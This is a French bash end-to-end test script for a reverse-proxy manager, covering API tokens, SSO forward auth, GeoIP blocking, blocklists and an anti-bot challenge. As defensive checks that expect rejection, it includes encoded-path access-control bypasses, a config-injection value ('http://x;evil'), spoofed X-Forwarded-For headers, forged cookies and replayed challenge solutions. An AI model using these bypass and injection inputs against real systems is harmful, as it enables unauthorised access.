enc() { local jar=$1 m=$2 u=$3 d=${4:-}; curl -s --path-as-is -o /dev/null -w "%{http_code}" ${jar:+-b $jar} -H "content-type: application/json" -X $m "$ADMIN$u" ${d:+-d "$d"}; }
check "chemins encodés refusés : sans session (/%61pi/users) ni gestionnaire (/api/%75sers)" '{ [[ $(enc "" GET /%61pi/users) == 400 && $(enc "" POST /%61pi/users "{\"email\":\"intrus@example.com\",\"password\":\"motdepasse-intrus\"}") == 400 && $(enc "" GET /%61pi/settings) == 400 ]]; } && { [[ $(api GET /api/users) != *intrus* ]]; } && { [[ $(enc $JM GET /api/%75sers) == 400 && $(enc $JM PUT /api/%75sers/1 "{\"name\":\"x\"}") == 400 && $(enc $JM GET /api/%75pdate) == 400 && $(as $JM GET /api/update) == 403 ]]; }'

echo "== Jetons d'API"
TK=$(api POST /api/tokens '{"name":"Script e2e"}' | grep -o '"token":"rpm_[^"]*"' | cut -d'"' -f4)
TR=$(api POST /api/tokens '{"name":"Lecture e2e","readOnly":true,"expiresDays":30}' | grep -o '"token":"rpm_[^"]*"' | cut -d'"' -f4)
bt() { local tok=$1 m=$2 u=$3 d=${4:-}; if [[ -n $d ]]; then curl -s -o /dev/null -w "%{http_code}" -H "Authorization: Bearer $tok" -H "content-type: application/json" -X $m "$ADMIN$u" -d "$d"; else curl -s -o /dev/null -w "%{http_code}" -H "Authorization: Bearer $tok" -X $m "$ADMIN$u"; fi; }
check "jeton créé (affiché une seule fois)" '[[ $TK == rpm_* && $(api GET /api/tokens) != *"$TK"* && $(api GET /api/tokens) != *hash* ]]'
check "jeton : lecture sans session, modification avec le rôle du compte" '{ [[ $(bt $TK GET /api/proxy-hosts) == 200 ]]; } && { [[ $(bt $TK POST /api/proxy-hosts "{\"domains\":\"tok.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000}") == 200 ]]; }'
check "jeton : lecture seule respectée, ni jetons ni mot de passe, jeton invalide refusé" '{ [[ $(bt $TR GET /api/streams) == 200 && $(bt $TR POST /api/crowdsec/decisions "{\"ip\":\"203.0.113.8\"}") == 403 ]]; } && { [[ $(bt $TK GET /api/tokens) == 403 && $(bt $TK PUT /api/me "{\"name\":\"x\"}") == 403 && $(bt $TK POST /api/me/2fa/setup) == 403 ]]; } && { [[ $(bt rpm_faux0000000000000000000000000 GET /api/proxy-hosts) == 401 ]]; }'
check "jeton : chemins encodés refusés (/api/%74okens, /%61pi/…)" '[[ $(curl -s --path-as-is -o /dev/null -w "%{http_code}" -H "Authorization: Bearer $TR" -H "content-type: application/json" -d "{\"name\":\"x\"}" $ADMIN/api/%74okens) == 400 && $(curl -s --path-as-is -o /dev/null -w "%{http_code}" -H "Authorization: Bearer $TR" -H "content-type: application/json" -X POST $ADMIN/%61pi/crowdsec/decisions -d "{\"ip\":\"203.0.113.8\"}") == 400 ]]'
check "jeton : audit attribué et dernière utilisation enregistrée" '{ [[ $(api GET /api/audit) == *"jeton « Script e2e »"* ]]; } && { [[ $(api GET /api/tokens) == *"\"lastUsedAt\":\"20"* ]]; }'
VT=$(curl -s -b $JV -H "content-type: application/json" -d '{"name":"Lecteur","readOnly":false}' $ADMIN/api/tokens | grep -o '"readOnly":[a-z]*')
check "jeton d un compte lecture seule : forcément en lecture seule" '[[ $VT == "\"readOnly\":true" ]]'
TID=$(api GET /api/tokens | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{console.log(JSON.parse(s).find(t=>t.name==='Script e2e').id)})")
api DELETE /api/tokens/$TID >/dev/null
check "jeton révoqué ou compte supprimé → refusé" '{ [[ $(bt $TK GET /api/proxy-hosts) == 401 ]]; } && { LID=$(api GET /api/users | node -e "let s=\"\";process.stdin.on(\"data\",d=>s+=d).on(\"end\",()=>{console.log(JSON.parse(s).find(u=>u.email===\"lecteur@example.com\").id)})"); api DELETE /api/users/$LID >/dev/null; [[ $(api GET /api/tokens) != *Lecteur\"* ]]; }'
api DELETE /api/crowdsec/decisions/$(api GET /api/crowdsec | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{const d=JSON.parse(s).decisions.find(x=>x.ip==='203.0.113.99');console.log(d?d.id:0)})") >/dev/null

echo "== SSO intégré par hôte (forward auth)"
RS="--resolve sso.test.lan:80:127.0.0.1"
check "hôte protégé par Authentik (sans config à écrire)" '[[ $(api POST /api/proxy-hosts "{\"domains\":\"sso.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"forwardAuth\":{\"enabled\":true,\"provider\":\"authentik\",\"url\":\"http://127.0.0.1:9000\",\"excludePaths\":\"/public/\"}}") == *"\"id\""* ]]'
check "Authentik intégré : redirection, utilisateur transmis, chemin exclu public" '{ [[ $(curl -s -o /dev/null -w "%{redirect_url}" $RS http://sso.test.lan/page) == "http://sso.test.lan/outpost.goauthentik.io/start?rd=http://sso.test.lan/page" ]]; } && { [[ $(curl -s $RS -b "ak_session=ok" http://sso.test.lan/page) == *"x-authentik-username\":\"robotboss\""* ]]; } && { [[ $(curl -s $RS http://sso.test.lan/public/app.json) == *"\"path\":\"/public/app.json\""* ]]; }'
check "Authelia : page de connexion puis Remote-User transmis" '{ SID=$(api GET /api/proxy-hosts | node -e "let s=\"\";process.stdin.on(\"data\",d=>s+=d).on(\"end\",()=>{console.log(JSON.parse(s).find(h=>h.domains[0]===\"sso.test.lan\").id)})"); api PUT /api/proxy-hosts/$SID "{\"domains\":\"sso.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"forwardAuth\":{\"enabled\":true,\"provider\":\"authelia\",\"url\":\"http://127.0.0.1:9000\"}}" >/dev/null; [[ $(curl -s -o /dev/null -w "%{redirect_url}" $RS http://sso.test.lan/x) == "https://auth.example.org/?rd=http%3A%2F%2Fsso.test.lan%2Fx" ]]; } && { [[ $(curl -s $RS -b "authelia_session=ok" http://sso.test.lan/x) == *"remote-user\":\"robotboss\""* ]]; }'
check "SSO intégré : location / personnalisé ou adresse invalide refusés" '{ [[ $(api POST /api/proxy-hosts "{\"domains\":\"sso2.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"advancedConfig\":\"location / { return 200; }\",\"forwardAuth\":{\"enabled\":true,\"url\":\"http://127.0.0.1:9000\"}}") == *"location /"* ]]; } && { [[ $(api POST /api/proxy-hosts "{\"domains\":\"sso3.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"forwardAuth\":{\"enabled\":true,\"url\":\"http://x;evil\"}}") == *invalide* ]]; }'
check "adresse invalide ou trop longue : 400 et 414, jamais 500" '[[ $(curl -s -o /dev/null -w "%{http_code}" $RS http://sso.test.lan/a%00b) == 400 && $(curl -s -o /dev/null -w "%{http_code}" $RS "http://sso.test.lan/$(head -c 9000 /dev/zero | tr "\0" a)") == 414 ]]'

echo "== Blocage par pays (GeoIP)"
BE=81.246.0.10; FR=90.0.0.10; BL=45.83.64.10; PR=91.0.0.20
for a in $BE $FR $BL $PR; do ip addr add $a/32 dev lo 2>/dev/null; done
trap 'for a in 81.246.0.10 90.0.0.10 45.83.64.10 91.0.0.20; do ip addr del $a/32 dev lo 2>/dev/null; done; '"${RESTORE:-true}" EXIT

echo "== Jetons d API : adresses autorisées et régénération"
IPT=$(api POST /api/tokens '{"name":"IP e2e","allowedIps":"127.0.0.1\n81.246.0.0/24"}')
TIP=$(echo "$IPT" | grep -o '"token":"rpm_[^"]*"' | cut -d'"' -f4); TIPID=$(echo "$IPT" | grep -o '"id":[0-9]*' | head -1 | cut -d: -f2)
btf() { curl -s -o /dev/null -w "%{http_code}" --interface $1 -H "Authorization: Bearer $2" ${3:+-H "X-Forwarded-For: $3"} $ADMIN/api/proxy-hosts; }
check "jeton : adresse invalide refusée à la création" '[[ $(api POST /api/tokens "{\"name\":\"x\",\"allowedIps\":\"192.168.1.0/33\"}") == *"Adresse autorisée invalide"* ]]'
check "jeton : accepté depuis une IP et une plage autorisées" '[[ $(btf 127.0.0.1 $TIP) == 200 && $(btf $BE $TIP) == 200 ]]'
check "jeton : refusé (403, adresse indiquée) depuis une autre adresse, même avec X-Forwarded-For falsifié" '[[ $(btf $FR $TIP) == 403 && $(btf $FR $TIP 127.0.0.1) == 403 ]] && [[ $(curl -s --interface $FR -H "Authorization: Bearer $TIP" $ADMIN/api/proxy-hosts) == *"non autorisé depuis"*"90.0.0.10"* ]]'
check "jeton : refus affiché et inscrit au journal d audit" '[[ $(api GET /api/tokens) == *"\"lastRefusedIp\":\"90.0.0.10\""* && $(api GET /api/audit) == *"adresse non autorisée"* ]]'
check "jeton : adresses modifiées (vide = toutes)" '[[ $(api PUT /api/tokens/$TIPID "{\"allowedIps\":\"\"}") == *"\"allowedIps\":[]"* && $(btf $FR $TIP) == 200 ]]'
api PUT /api/tokens/$TIPID '{"allowedIps":["127.0.0.1"],"name":"IP e2e 2"}' >/dev/null
NEWT=$(api POST /api/tokens/$TIPID/regenerate | grep -o '"token":"rpm_[^"]*"' | cut -d'"' -f4)
check "jeton régénéré : ancien secret refusé, nouveau accepté, réglages conservés" '[[ -n $NEWT && $NEWT != $TIP && $(btf 127.0.0.1 $TIP) == 401 && $(btf 127.0.0.1 $NEWT) == 200 && $(btf $FR $NEWT) == 403 ]] && [[ $(api GET /api/tokens) == *"IP e2e 2"*"\"allowedIps\":[\"127.0.0.1\"]"* ]]'
check "jeton : ni modification ni régénération avec un jeton, ni par un autre compte" '[[ $(bt $NEWT POST /api/tokens/$TIPID/regenerate) == 403 && $(curl -s -b $JM -o /dev/null -w "%{http_code}" -X POST $ADMIN/api/tokens/$TIPID/regenerate) == 404 && $(curl -s -b $JM -o /dev/null -w "%{http_code}" -H "content-type: application/json" -X PUT -d "{\"allowedIps\":\"\"}" $ADMIN/api/tokens/$TIPID) == 404 ]]'
api DELETE /api/tokens/$TIPID >/dev/null
from() { curl -s -o /dev/null -w "%{http_code}" --interface $1 --resolve $2:80:$1 "http://$2${3:-/}"; }
check "hôte réservé à la Belgique" '[[ $(api POST /api/proxy-hosts "{\"domains\":\"geo.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"geo\":{\"mode\":\"allow\",\"countries\":[\"BE\"]}}") == *"\"id\""* ]]'
check "Belgique seule : belge servi, français refusé, LAN et ACME jamais bloqués" '{ [[ $(from $BE geo.test.lan) == 200 ]]; } && { [[ $(from $FR geo.test.lan) == 403 ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" --resolve geo.test.lan:80:127.0.0.1 http://geo.test.lan/) == 200 ]]; } && { [[ $(from $FR geo.test.lan /.well-known/acme-challenge/test) != 403 ]]; }'
check "plages belges présentes dans nginx" 'grep -q " BE;" $NG/crowdsec/geo.conf'
GID=$(api GET /api/proxy-hosts | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{console.log(JSON.parse(s).find(h=>h.domains[0]==='geo.test.lan').id)})")
api PUT /api/proxy-hosts/$GID '{"domains":"geo.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"geo":{"mode":"deny","countries":["FR"]}}' >/dev/null
check "modes bloquer/autoriser, code pays inconnu refusé" '{ [[ $(from $FR geo.test.lan) == 403 && $(from $BE geo.test.lan) == 200 && $(from $EXT geo.test.lan) == 200 ]]; } && { api PUT /api/proxy-hosts/$GID "{\"domains\":\"geo.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"geo\":{\"mode\":\"allow\",\"countries\":[\"BE\",\"FR\"]}}" >/dev/null; [[ $(from $EXT geo.test.lan) == 403 && $(from $FR geo.test.lan) == 200 ]]; } && { [[ $(api PUT /api/proxy-hosts/$GID "{\"domains\":\"geo.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"geo\":{\"mode\":\"deny\",\"countries\":[\"XQ\"]}}") == *inconnu* ]]; }'
echo "== Blocage par pays global (Paramètres)"
api PUT /api/settings/geo '{"mode":"deny","countries":["FR"]}' >/dev/null
check "règle globale « bloquer » : tous les hôtes et le site par défaut" '{ [[ $(from $FR open.test.lan /x) == 403 && $(from $BE open.test.lan /x) == 200 ]]; } && { [[ $(from $FR inconnu.test.lan /x) == 403 ]]; }'
check "règle globale : panel non concerné par défaut" '[[ $(curl -s -o /dev/null -w "%{http_code}" --interface $FR http://$FR:8081/api/auth/status) == 200 ]]'
api PUT /api/settings/geo '{"mode":"deny","countries":["FR"],"panel":true}' >/dev/null
check "règle globale + option panel : panel refusé" '[[ $(curl -s -o /dev/null -w "%{http_code}" --interface $FR http://$FR:8081/api/auth/status) == 403 ]]'
TG=$(api POST /api/tokens '{"name":"Geo e2e"}' | grep -o '"token":"rpm_[^"]*"' | cut -d'"' -f4)
check "garde-fou : règle qui bloquerait l administrateur refusée" '[[ $(curl -s -H "Authorization: Bearer $TG" --interface $BE -H "content-type: application/json" -X PUT http://$BE:8081/api/settings/geo -d "{\"mode\":\"allow\",\"countries\":[\"FR\"],\"panel\":true}") == *"bloquerait"* ]]'
api PUT /api/settings/geo '{"mode":"allow","countries":["BE"]}' >/dev/null
check "règle globale « autoriser » : seule la Belgique passe" '[[ $(from $BE open.test.lan /x) == 200 && $(from $FR open.test.lan /x) == 403 && $(from $EXT open.test.lan /x) == 403 ]]'
check "règle globale : réseau local et ACME jamais bloqués" '[[ $(curl -s -o /dev/null -w "%{http_code}" --resolve open.test.lan:80:127.0.0.1 http://open.test.lan/x) == 200 && $(from $FR open.test.lan /.well-known/acme-challenge/t) != 403 ]]'
OID=$(api GET /api/proxy-hosts | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{console.log(JSON.parse(s).find(h=>h.domains[0]==='open.test.lan').id)})")
OPEN=$(api GET /api/proxy-hosts | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{const h=JSON.parse(s).find(h=>h.domains[0]==='open.test.lan');h.geo={mode:'off',countries:[],ignoreGlobal:true};console.log(JSON.stringify(h))})")
api PUT /api/proxy-hosts/$OID "$OPEN" >/dev/null
check "règle globale : hôte exclu servi et listé, règle lisible par tous" '{ [[ $(from $FR open.test.lan /x) == 200 && $(from $FR geo.test.lan) == 403 ]]; } && { [[ $(api GET /api/settings) == *"\"geoExcluded\":[\"open.test.lan\"]"* ]]; } && { [[ $(api GET /api/geo/global) == *"\"mode\":\"allow\""* ]]; }'
api PUT /api/proxy-hosts/$OID "${OPEN/\"ignoreGlobal\":true/\"ignoreGlobal\":false}" >/dev/null
api PUT /api/crowdsec/settings '{"blockedCountries":["FR"]}' >/dev/null
check "compatibilité : ancien réglage CrowdSec → règle globale" '[[ $(api GET /api/settings) == *"\"geoBlock\":{\"mode\":\"deny\",\"countries\":[\"FR\"],\"panel\":true}"* ]]'
api PUT /api/settings/geo '{"mode":"off"}' >/dev/null
check "règle globale désactivée → de nouveau servi" '[[ $(from $FR open.test.lan /x) == 200 && $(from $FR inconnu.test.lan /x) != 403 ]]'

echo "== Localisation des IP (corrections et mise à jour DB-IP)"
check "test d adresse et corrections invalides refusées" '{ [[ $(api GET "/api/geo/lookup?ip=$FR") == *"\"country\":\"FR\""* && $(api GET "/api/geo/lookup?ip=192.168.1.5") == *"\"country\":\"LAN\""* ]]; } && { [[ $(api GET "/api/geo/lookup?ip=pas-une-ip") == *invalide* ]]; } && { [[ $(api PUT /api/settings/geo-data "{\"overrides\":[{\"cidr\":\"90.0.0.0/4\",\"country\":\"BE\"}]}") == *large* && $(api PUT /api/settings/geo-data "{\"overrides\":[{\"cidr\":\"90.0.0.10\",\"country\":\"\"}]}") == *pays* ]]; }'
api PUT /api/settings/geo-data "{\"overrides\":[{\"cidr\":\"90.0.0.7/24\",\"country\":\"BE\",\"note\":\"Opérateur mal localisé\"}]}" >/dev/null
check "correction enregistrée (adresse ramenée au début de la plage)" '[[ $(api GET /api/settings) == *"\"cidr\":\"90.0.0.0/24\",\"country\":\"BE\""* ]]'
check "correction appliquée au test d adresse" '[[ $(api GET "/api/geo/lookup?ip=$FR") == *"\"country\":\"BE\",\"base\":\"FR\""* ]]'
api PUT /api/settings/geo '{"mode":"allow","countries":["BE"]}' >/dev/null
check "correction appliquée par nginx (blocage par pays)" '[[ $(from $FR inconnu.test.lan /x) != 403 && $(from $EXT inconnu.test.lan /x) == 403 ]] && grep -q "90.0.0.0/24 BE;" $NG/crowdsec/geo.conf'
check "correction jamais appliquée au réseau local" 'api PUT /api/settings/geo-data "{\"overrides\":[{\"cidr\":\"127.0.0.0/8\",\"country\":\"FR\"}]}" >/dev/null; [[ $(curl -s -o /dev/null -w "%{http_code}" --resolve open.test.lan:80:127.0.0.1 http://open.test.lan/x) == 200 && $(api GET "/api/geo/lookup?ip=127.0.0.1") == *"\"country\":\"LAN\""* ]]'
api PUT /api/settings/geo-data '{"overrides":[]}' >/dev/null
check "sans correction : France de nouveau refusée" '[[ $(from $FR inconnu.test.lan /x) == 403 ]]'
check "état de la base : livrée avec RPM (DB-IP)" '[[ $(api GET /api/geo/status) == *"\"origin\":\"embedded\""* && $(api GET /api/geo/status) == *"DB-IP"* ]]'
node tests/make-dbip.mjs /tmp/e2e/dbip.csv.gz >/dev/null
check "mise à jour DB-IP : installée, utilisée, nginx régénéré, réservée aux admins" '{ [[ $(api POST /api/geo/update) == *"\"origin\":\"updated\""* && -s $DATA/geo/geo-country.bin.gz ]]; } && { [[ $(api GET "/api/geo/lookup?ip=$FR") == *"\"base\":\"BE\""* && $(api GET "/api/geo/lookup?ip=$BE") == *"\"base\":\"BE\""* ]]; } && { [[ $(from $FR inconnu.test.lan /x) != 403 ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" -b $JM -X POST $ADMIN/api/geo/update) == 403 ]]; }'
rm -f /tmp/e2e/dbip.csv.gz
check "mise à jour impossible : base conservée, retour à la base embarquée" '{ [[ $(api POST /api/geo/update) == *"\"error\":\"fichier reçu invalide"* && $(api GET /api/geo/status) == *"\"origin\":\"updated\""* ]]; } && { [[ $(api POST /api/geo/reset) == *"\"origin\":\"embedded\""* && $(api GET "/api/geo/lookup?ip=$FR") == *"\"base\":\"FR\""* && $(from $FR inconnu.test.lan /x) == 403 ]]; }'
api PUT /api/settings/geo '{"mode":"off"}' >/dev/null

echo "== Listes de blocage communautaires"
api PUT /api/crowdsec/settings '{"customBlocklists":[{"name":"Liste de test","url":"http://127.0.0.1:9000/blocklist.txt"}]}' >/dev/null
for i in $(seq 1 40); do [[ $(api GET /api/crowdsec | grep -o '"count":2') ]] && grep -q "45.83.64.10 1;" $NG/crowdsec/bans.conf 2>/dev/null && break; sleep 0.5; done
# Attend que nginx applique la liste : un seul refus obtenu ici, les compteurs vérifiés plus bas sont exacts
attends '[[ $(from $BL open.test.lan /x) == 403 ]]'; BLOK=$?
check "liste téléchargée : adresses locales/réservées écartées (2 entrées)" '[[ $(api GET /api/crowdsec | grep -o "\"label\":\"Liste de test\"[^}]*\"count\":[0-9]*" | grep -o "count\":[0-9]*") == "count\":2" ]]'
check "liste de blocage : appliquée (HTTP, panel, streams), exceptions locales prioritaires" '{ grep -q "45.83.64.10 1;" $NG/crowdsec/bans.conf && grep -q "10.0.0.0/8 0;" $NG/crowdsec/bans.conf && ! grep -q "198.51.100.0/24 1;" $NG/crowdsec/bans.conf; } && { [[ $BLOK == 0 && $(from $BE open.test.lan /x) == 200 ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" --interface $BL http://$BL:8081/api/auth/status) == 403 ]]; } && { grep -q "deny 45.83.64.10;" $NG/crowdsec/stream-deny.conf; }'
attends '[[ $(api GET /api/crowdsec | grep -o "\"label\":\"Liste de test\"[^}]*\"blocked\":[0-9]*" | grep -o "[0-9]*$") -ge 1 ]]'
check "requêtes refusées par la liste comptées" '[[ $(api GET /api/crowdsec | grep -o "\"label\":\"Liste de test\"[^}]*\"blocked\":[0-9]*" | grep -o "[0-9]*$") -ge 1 ]]'
from $BL open.test.lan /y >/dev/null; attends '[[ $(api GET /api/crowdsec) == *"\"scenario\":\"blocklist\""*"\"blocked\":2"* ]]'
check "historique : requêtes de la liste regroupées (adresse, liste, compteur)" '[[ $(api GET /api/crowdsec) == *"\"ip\":\"$BL\",\"country\":"*"\"scenario\":\"blocklist\""*"Liste communautaire : Liste de test"*"\"status\":\"listed\""*"\"blocked\":2"* ]]'
check "historique : une seule entrée par adresse et par liste" '[[ $(api GET /api/crowdsec | grep -o "\"scenario\":\"blocklist\"" | wc -l) == 1 ]]'
check "historique : listes absentes des statistiques de détection" '[[ $(api GET /api/crowdsec) != *"\"scenarios\":{"*"\"blocklist\":"*"},\"decisions\""* ]]'
api PUT /api/crowdsec/settings '{"whitelist":"45.83.64.10"}' >/dev/null
check "liste blanche prioritaire sur les listes" '[[ $(from $BL open.test.lan /x) == 200 ]]'
api PUT /api/crowdsec/settings '{"whitelist":"","customBlocklists":[]}' >/dev/null
check "liste retirée → adresse de nouveau servie" '[[ $(from $BL open.test.lan /x) == 200 ]]'
api PUT /api/crowdsec/settings '{"blocklists":{"spamhaus-drop":true}}' >/dev/null
for i in $(seq 1 40); do [[ $(api GET /api/crowdsec | grep -o '"label":"Spamhaus DROP"[^}]*"error":"[^"]') ]] && break; sleep 0.5; done
check "liste injoignable : erreur affichée, rien de cassé" '[[ $(api GET /api/crowdsec | grep -o "\"label\":\"Spamhaus DROP\"[^}]*\"error\":\"[^\"]*\"") == *error* && $(curl -s -o /dev/null -w "%{http_code}" $R http://open.test.lan/x) == 200 ]]'
api PUT /api/crowdsec/settings '{"blocklists":{"spamhaus-drop":false}}' >/dev/null
check "gestionnaire : ne peut pas actualiser les listes" '[[ $(as $JM POST /api/crowdsec/blocklists/refresh "{}") == 403 ]]'
hid() { api GET /api/proxy-hosts | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{console.log(JSON.parse(s).find(h=>h.domains[0]==='$1').id)})"; }
fetchp() { curl -s -o "$4" -w "%{http_code}" --interface $1 --resolve $2:80:$1 ${5:+-c $5} "http://$2$3"; }
echo "== Défi anti-robots"
check "défi : pays dispensés obligatoires en mode « sauf ces pays »" '[[ $(api POST /api/proxy-hosts "{\"domains\":\"chx.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"challenge\":{\"mode\":\"countries\"}}") == *"au moins un pays"* ]]'
check "défi : durée de validité invalide refusée" '[[ $(api POST /api/proxy-hosts "{\"domains\":\"chx.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"challenge\":{\"mode\":\"all\",\"hours\":5}}") == *"validité"* ]]'
api POST /api/proxy-hosts '{"domains":"chal.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"challenge":{"mode":"all","difficulty":"low","excludePaths":"/api/"}}' >/dev/null
CHAL=$(hid chal.test.lan)
check "défi : réseau local jamais concerné" '[[ $(curl -s -o /dev/null -w "%{http_code}" --resolve chal.test.lan:80:127.0.0.1 http://chal.test.lan/) == 200 ]]'
check "défi : page de vérification (403) avec CSP stricte" '{ [[ $(fetchp $FR chal.test.lan /page /tmp/e2e/chal.html) == 403 ]] && grep -q "Vérification de votre navigateur" /tmp/e2e/chal.html; } && { [[ $(curl -s -D - -o /dev/null --interface $FR --resolve chal.test.lan:80:$FR http://chal.test.lan/ | grep -i "^content-security-policy") == *"nonce-"* ]]; }'
check "défi : chemin exclu, robot connu et ACME passent, curl bloqué" '{ [[ $(from $FR chal.test.lan /api/v1) == 200 ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" -A "Mozilla/5.0 (compatible; Googlebot/2.1)" --interface $FR --resolve chal.test.lan:80:$FR http://chal.test.lan/) == 200 ]]; } && { [[ $(from $FR chal.test.lan /x) == 403 ]]; } && { [[ $(from $FR chal.test.lan /.well-known/acme-challenge/t) != 403 ]]; }'
SOL=$(node tests/solve-challenge.mjs /tmp/e2e/chal.html)
check "défi résolu → cookies posés, site servi" '{ [[ $(curl -s -c /tmp/e2e/chal.jar --interface $FR --resolve chal.test.lan:80:$FR -H "content-type: application/json" -d "$SOL" http://chal.test.lan/.rpm-challenge/verify) == *"\"ok\":true"* ]] && grep -q rpm_ch /tmp/e2e/chal.jar; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" -b /tmp/e2e/chal.jar --interface $FR --resolve chal.test.lan:80:$FR http://chal.test.lan/page) == 200 ]]; }'
check "défi : rejeu, fausse solution, autre IP et cookie falsifié refusés" '{ [[ $(curl -s --interface $FR --resolve chal.test.lan:80:$FR -H "content-type: application/json" -d "$SOL" http://chal.test.lan/.rpm-challenge/verify) == *"déjà utilisé"* ]]; } && { [[ $(fetchp $FR chal.test.lan / /tmp/e2e/chal2.html) == 403 && $(curl -s --interface $FR --resolve chal.test.lan:80:$FR -H "content-type: application/json" -d "{\"c\":\"$(grep -o "data-c=\"[^\"]*" /tmp/e2e/chal2.html | cut -d\" -f2)\",\"n\":\"zzzz\"}" http://chal.test.lan/.rpm-challenge/verify) == *"incorrecte"* ]]; } && { [[ $(curl -s --interface $BE --resolve chal.test.lan:80:$BE -H "content-type: application/json" -d "$(node tests/solve-challenge.mjs /tmp/e2e/chal2.html)" http://chal.test.lan/.rpm-challenge/verify) == *"invalide"* ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" -b /tmp/e2e/chal.jar --interface $BE --resolve chal.test.lan:80:$BE http://chal.test.lan/page) == 403 ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" -b "rpm_ch=AAAAAAAAAAAAAAAAAAAAAA; rpm_ce=9999999999" --interface $FR --resolve chal.test.lan:80:$FR http://chal.test.lan/page) == 403 ]]; }'
check "défi : pages internes inaccessibles, clés masquées" '{ [[ $(curl -s -o /dev/null -w "%{http_code}" $ADMIN/__rpm/challenge) == 404 && $(curl -s -o /dev/null -w "%{http_code}" -H "X-RPM-Internal: x" --interface $FR --resolve chal.test.lan:80:$FR http://chal.test.lan/__rpm/challenge) == 403 ]]; } && { [[ $(api GET /api/proxy-hosts/$CHAL/nginx) == *"secure_link_md5"*"••••"* ]]; }'
api PUT /api/proxy-hosts/$CHAL '{"domains":"chal.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"challenge":{"mode":"countries","countries":["BE"],"difficulty":"low","allowBots":false}}' >/dev/null
check "défi « sauf ces pays » : Belgique dispensée, France vérifiée" '[[ $(from $BE chal.test.lan /x) == 200 && $(from $FR chal.test.lan /x) == 403 ]]'
check "défi : option robots désactivée → Googlebot vérifié aussi" '[[ $(curl -s -o /dev/null -w "%{http_code}" -A "Googlebot/2.1" --interface $FR --resolve chal.test.lan:80:$FR http://chal.test.lan/) == 403 ]]'
check "défi : compteurs (affichés / réussis)" '[[ $(api GET /api/challenge/stats) == *"\"$CHAL\":{\"shown\":"* ]]'

echo "== Défi anti-robots global (Paramètres)"
api POST /api/proxy-hosts '{"domains":"glob.test.lan","forwardHost":"127.0.0.1","forwardPort":9000}' >/dev/null
GLOB=$(hid glob.test.lan)
check "défi global : gestionnaire ne peut pas le modifier" '[[ $(as $JM PUT /api/settings/challenge "{\"mode\":\"all\"}") == 403 ]]'
api PUT /api/settings/challenge '{"mode":"all","difficulty":"low","excludePaths":"/health"}' >/dev/null
check "défi global : appliqué, chemins exclus, la règle propre l emporte" '{ [[ $(from $FR glob.test.lan /x) == 403 && $(curl -s -o /dev/null -w "%{http_code}" --resolve glob.test.lan:80:127.0.0.1 http://glob.test.lan/x) == 200 ]]; } && { [[ $(from $FR glob.test.lan /health) == 200 ]]; } && { [[ $(from $BE chal.test.lan /x) == 200 && $(from $FR chal.test.lan /x) == 403 ]]; }'
check "défi global : origine affichée dans la liste des hôtes" '[[ $(api GET /api/proxy-hosts) == *"\"challengeSource\":\"global\""*"\"challengeSource\":\"host\""* || $(api GET /api/proxy-hosts) == *"\"challengeSource\":\"host\""*"\"challengeSource\":\"global\""* ]]'
api PUT /api/proxy-hosts/$GLOB '{"domains":"glob.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"challenge":{"mode":"off","excludePaths":"/sync/"}}' >/dev/null
check "défi global : chemins propres à l hôte ajoutés" '[[ $(from $FR glob.test.lan /sync/a) == 200 && $(from $FR glob.test.lan /health) == 200 && $(from $FR glob.test.lan /x) == 403 ]]'
api PUT /api/proxy-hosts/$GLOB '{"domains":"glob.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"challenge":{"mode":"off","ignoreGlobal":true}}' >/dev/null
check "défi global : hôte exclu servi et listé, lisible en lecture seule" '{ [[ $(from $FR glob.test.lan /x) == 200 ]]; } && { [[ $(api GET /api/settings) == *"\"challengeExcluded\":[\"glob.test.lan\"]"* ]]; } && { TRG=$(api POST /api/tokens "{\"name\":\"Lecture défi\",\"readOnly\":true}" | grep -o "\"token\":\"rpm_[^\"]*\"" | cut -d\" -f4); [[ $(curl -s -H "Authorization: Bearer $TRG" $ADMIN/api/challenge/global) == *"\"mode\":\"all\""* ]]; }'
api PUT /api/settings/challenge '{"mode":"off"}' >/dev/null
check "défi global désactivé → hôtes servis" 'api PUT /api/proxy-hosts/$GLOB "{\"domains\":\"glob.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000}" >/dev/null; [[ $(from $FR glob.test.lan /x) == 200 ]]'
api DELETE /api/proxy-hosts/$GLOB >/dev/null

echo "== Liens d'accès temporaires"
ALG=$(api POST /api/access-lists '{"name":"Invités e2e","items":[{"username":"papa","password":"secret123"}],"clients":[]}' | node -pe "JSON.parse(require('fs').readFileSync(0)).id")
api POST /api/proxy-hosts "{\"domains\":\"prive.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"accessListId\":$ALG,\"geo\":{\"mode\":\"allow\",\"countries\":[\"BE\"]},\"challenge\":{\"mode\":\"all\",\"difficulty\":\"low\"}}" >/dev/null
